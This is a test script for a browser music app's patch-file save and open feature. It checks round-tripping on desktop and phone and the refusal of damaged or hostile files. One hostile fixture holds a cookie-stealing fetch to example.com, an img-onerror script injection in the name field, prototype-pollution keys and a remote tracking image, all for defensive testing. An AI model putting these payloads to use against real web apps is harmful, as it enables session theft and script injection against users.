// Check for PLAN 30 (roadmap 1.28): patches kept by name on the device, and as files.
//   format - every formula shipped in src passes the trial a file's formulas get, and files
//            that are damaged, too big, from another version or hostile are refused or lose
//            only the bad parts
//   app    - in a built dist/, on a 1440 px desktop and a 390 px phone, playing: move every
//            slider and menu, save by name and as a file with the picture, move everything
//            again, open the saved one; then open the file in a browser that has never seen
//            the app. Every control must read as it was saved, the picture must match, and
//            there must be sound. Then delete, undo, reload; hostile files; refused storage.
//   node scripts/patch-file-check.mjs [distDir] [--json out.json] [--shots dir]
import fs from 'node:fs';
import path from 'node:path';
import { chromium, root, load, serve, screens, hook, listen, click, openAll, controls, differ, choosePatch, moveAll, still, type, look, pictureGap } from './patch-app.mjs';

const args = process.argv.slice(2);
const opt = (k) => { const i = args.indexOf(k); return i >= 0 ? args[i + 1] : null; };
const shots = opt('--shots');
const dir = path.resolve(args.find((a, i) => !a.startsWith('--') && !['--json', '--shots'].includes(args[i - 1])) || 'dist');
const out = {}, fails = [];
const want = (ok, what) => { if (!ok) fails.push(what); return ok; };

// ---- format
const F = load('patch/patchFile.ts');
const src = fs.readdirSync(path.join(root, 'src'), { recursive: true }).filter(f => /\.tsx?$/.test(f)).map(f => fs.readFileSync(path.join(root, 'src', f), 'utf8')).join('\n');
const formulas = [...src.matchAll(/formula[XY]: (["'])(.*?)\1/g)].map(m => m[2]);
const lost = formulas.filter(f => F.readPatch(F.writePatch('x', { bpm: 90, formulaX: f })).patch?.formulaX !== f);
out.format = { formulas: formulas.length, formulasKept: formulas.length - lost.length };
want(formulas.length > 60, `format: only ${formulas.length} formulas read (the check is broken)`);
want(!lost.length, `format: shipped formulas turned down: ${lost.slice(0, 3).join(' | ')}`);
const file = (data, more) => JSON.stringify({ app: 'chromesthesia', version: 1, name: 'x', data, ...more });
const refused = {
  'not JSON': '{"app":', 'null': 'null', 'a list': '[1]', 'another app': JSON.stringify({ app: 'x', version: 1, data: { bpm: 90 } }), 'another version': file({ bpm: 90 }, { version: 2 }),
  'nothing usable': file({ bpm: 'fast' }), 'nested 100,000 deep': '['.repeat(1e5) + ']'.repeat(1e5), 'too big': file({ bpm: 90, pad: 'x'.repeat(F.MAX_FILE_BYTES) }),
};
for (const [k, t] of Object.entries(refused)) want(F.readPatch(t).problem, `format: ${k} was not refused`);
const HOSTILE = file({
  bpm: 91, formulaX: 'fetch("https://example.com/" + document.cookie)', formulaY: 'w/', qMod: 1e9, baseFreq: 'loud', adsr: new Array(1e4).fill({}),
  characterParams: { __proto__: null, a: 'x' }, visualPalette: ['url(https://example.com/x)'], enabledVoices: [true], rack: { model: 'constructor' }, constructor: 1,
}, { name: '<img src=x onerror="window.__ran=1">\u202Eevil\u0000', picture: 'https://example.com/spy.jpg' });
const h = F.readPatch(HOSTILE);
out.format.hostileKept = h.patch;
want(JSON.stringify(h.patch) === '{"qMod":50,"bpm":91}', `format: hostile file gave ${JSON.stringify(h.patch)}`);
want(h.picture === null && F.readPatch(file({ bpm: 9 }, { picture: 'data:image/svg+xml;base64,AAAA' })).picture === null, 'format: a picture that is not JPEG data was taken');
want(!/[\u202E\u0000]/.test(h.name), 'format: the name kept control characters');
want(F.patchFileName('../a/b:c') === '-a-b-c.chromesthesia.json', `format: file name ${F.patchFileName('../a/b:c')}`);

// ---- the app
const { srv, url } = await serve(dir);
const b = await chromium.launch({ args: ['--autoplay-policy=no-user-gesture-required'] });
const errs = [], calls = [];
const open = async (o, init) => {
  const ctx = await b.newContext({ ...o, acceptDownloads: true }); await ctx.addInitScript(hook); if (init) await ctx.addInitScript(init);
  const pg = await ctx.newPage(); pg.on('pageerror', e => errs.push(e.message)); pg.on('request', r => { if (r.url().includes('example.com')) calls.push(r.url()); });
  await pg.goto(url); await pg.waitForTimeout(1500); return pg;
};
const play = async (pg) => { await pg.evaluate(() => document.querySelector('[data-testid="tap-to-play"]')?.click()); await pg.waitForTimeout(800); };
const said = (pg) => pg.evaluate(() => document.querySelector('[data-testid="your-patches"] [role=status]').textContent);
const pick = async (pg, name, text) => { await pg.locator('[data-testid="your-patches"] input[type=file]').setInputFiles({ name, mimeType: 'application/json', buffer: Buffer.from(text) }); await pg.waitForTimeout(800); };
const saveFile = async (pg) => { const [d] = await Promise.all([pg.waitForEvent('download'), click(pg, 'Save to a file')]); return { name: d.suggestedFilename(), text: fs.readFileSync(await d.path(), 'utf8') }; };
const names = (pg) => pg.evaluate(() => [...document.querySelectorAll('[data-testid="your-patches"] li')].map(l => l.textContent));

await Promise.all(Object.entries(screens).map(async ([name, o]) => {
  const r = out[name] = {}, pg = await open(o);
  await play(pg); await openAll(pg);
  await choosePatch(pg, name === 'phone' ? 'Slow Voltage' : 'Bioluminescence'); await pg.waitForTimeout(300);
  await click(pg, 'Toggle Drone'); await click(pg, 'Toggle Sequencer');
  r.moved = await moveAll(pg); await still(pg);
  await type(pg, 'your-patches', 'Night Drive'); await pg.waitForTimeout(100); await click(pg, 'Save'); await pg.waitForTimeout(200);
  const saved = await controls(pg), picture = await look(pg);
  await pg.evaluate(() => document.querySelector('[data-testid="your-patches"] input[type=checkbox]').click());
  const f = await saveFile(pg); r.fileKB = f.text.length / 1024; r.fileName = f.name;
  want(f.name === 'Night Drive.chromesthesia.json', `${name}: the file is called ${f.name}`);
  r.libraryBytes = await pg.evaluate(() => localStorage.getItem('chromesthesia.patches').length);

  await choosePatch(pg, 'First Light'); await pg.waitForTimeout(200); await moveAll(pg, 3); await pg.waitForTimeout(300);
  const away = await controls(pg); r.controls = saved.length; r.movedAway = differ(saved, away).length;
  want(r.movedAway > 60, `${name}: only ${r.movedAway} controls moved away (the check is broken)`);
  await click(pg, 'Open Night Drive'); await pg.waitForTimeout(800);
  const back = await controls(pg), gone = differ(saved, back); r.openedAsSaved = saved.length - gone.length;
  want(!gone.length && back.length === saved.length, `${name}: opened from the list, ${gone.length} of ${saved.length} differ: ${gone.slice(0, 5).join('; ')}`);
  r.soundDb = await listen(pg); want(r.soundDb > -50, `${name}: ${r.soundDb.toFixed(1)} dB after opening while playing`);
  if (shots) { await pg.locator('[data-testid="your-patches"]').scrollIntoViewIfNeeded(); await pg.screenshot({ path: path.join(shots, `${name}-perf.png`) }); }

  await click(pg, 'Delete Night Drive'); await pg.waitForTimeout(100); want(!(await names(pg)).length, `${name}: not deleted`);
  await click(pg, 'Undo'); await pg.waitForTimeout(100);
  await pg.reload(); await pg.waitForTimeout(1500); await openAll(pg);
  want((await names(pg)).join() === 'Night Drive', `${name}: after delete, undo and a reload the list is "${await names(pg)}"`);
  await pg.context().close();

  // Someone else opens the file.
  const other = await open(o); await play(other); await openAll(other);
  await pick(other, f.name, f.text);
  const there = await controls(other), off = differ(saved, there); r.fileAsSaved = saved.length - off.length;
  want(!off.length && there.length === saved.length, `${name}: from the file, ${off.length} of ${saved.length} differ: ${off.slice(0, 5).join('; ')}`);
  r.pictureGap = pictureGap(picture, await look(other)); want(r.pictureGap <= 4, `${name}: the picture is off by ${r.pictureGap.toFixed(1)} of 255`);
  r.fileSoundDb = await listen(other); want(r.fileSoundDb > -50, `${name}: ${r.fileSoundDb.toFixed(1)} dB from the file`);
  // And one that means harm: only its two good fields count, over the defaults.
  await pick(other, 'x.json', HOSTILE); r.hostile = await said(other);
  want(/Opened/.test(r.hostile) && !await other.evaluate(() => window.__ran), `${name}: hostile file: ${r.hostile}`);
  r.hostileSoundDb = await listen(other); want(r.hostileSoundDb > -60, `${name}: hostile file silenced the app`);
  const before = await controls(other);
  await pick(other, 'x.json', refused['another version']); want(/different version/.test(await said(other)), `${name}: another version: ${await said(other)}`);
  want(!differ(before, await controls(other)).length, `${name}: a refused file changed something`);
  await other.context().close();
}));

const pg = await open(screens.desktop, () => { Storage.prototype.setItem = () => { throw new DOMException('full', 'QuotaExceededError'); }; });
await play(pg); await openAll(pg); await click(pg, 'Save'); await pg.waitForTimeout(100);
out.storageFull = await said(pg); want(/won't keep it/.test(out.storageFull), `storage full: ${out.storageFull}`);
want(F.readPatch((await saveFile(pg)).text).skipped === 0, 'storage full: the file is not whole');
await b.close(); srv.close();
want(!errs.length, `page errors: ${[...new Set(errs)].slice(0, 3).join(' | ')}`);
want(!calls.length, `a file made the app call ${calls[0]}`);
if (opt('--json')) fs.writeFileSync(opt('--json'), JSON.stringify(out, null, 2));
console.log(JSON.stringify(out, (k, v) => typeof v === 'number' ? Math.round(v * 10) / 10 : v, 1));
if (fails.length) { console.error('FAIL\n' + fails.join('\n')); process.exit(1); }
console.log('PASS');
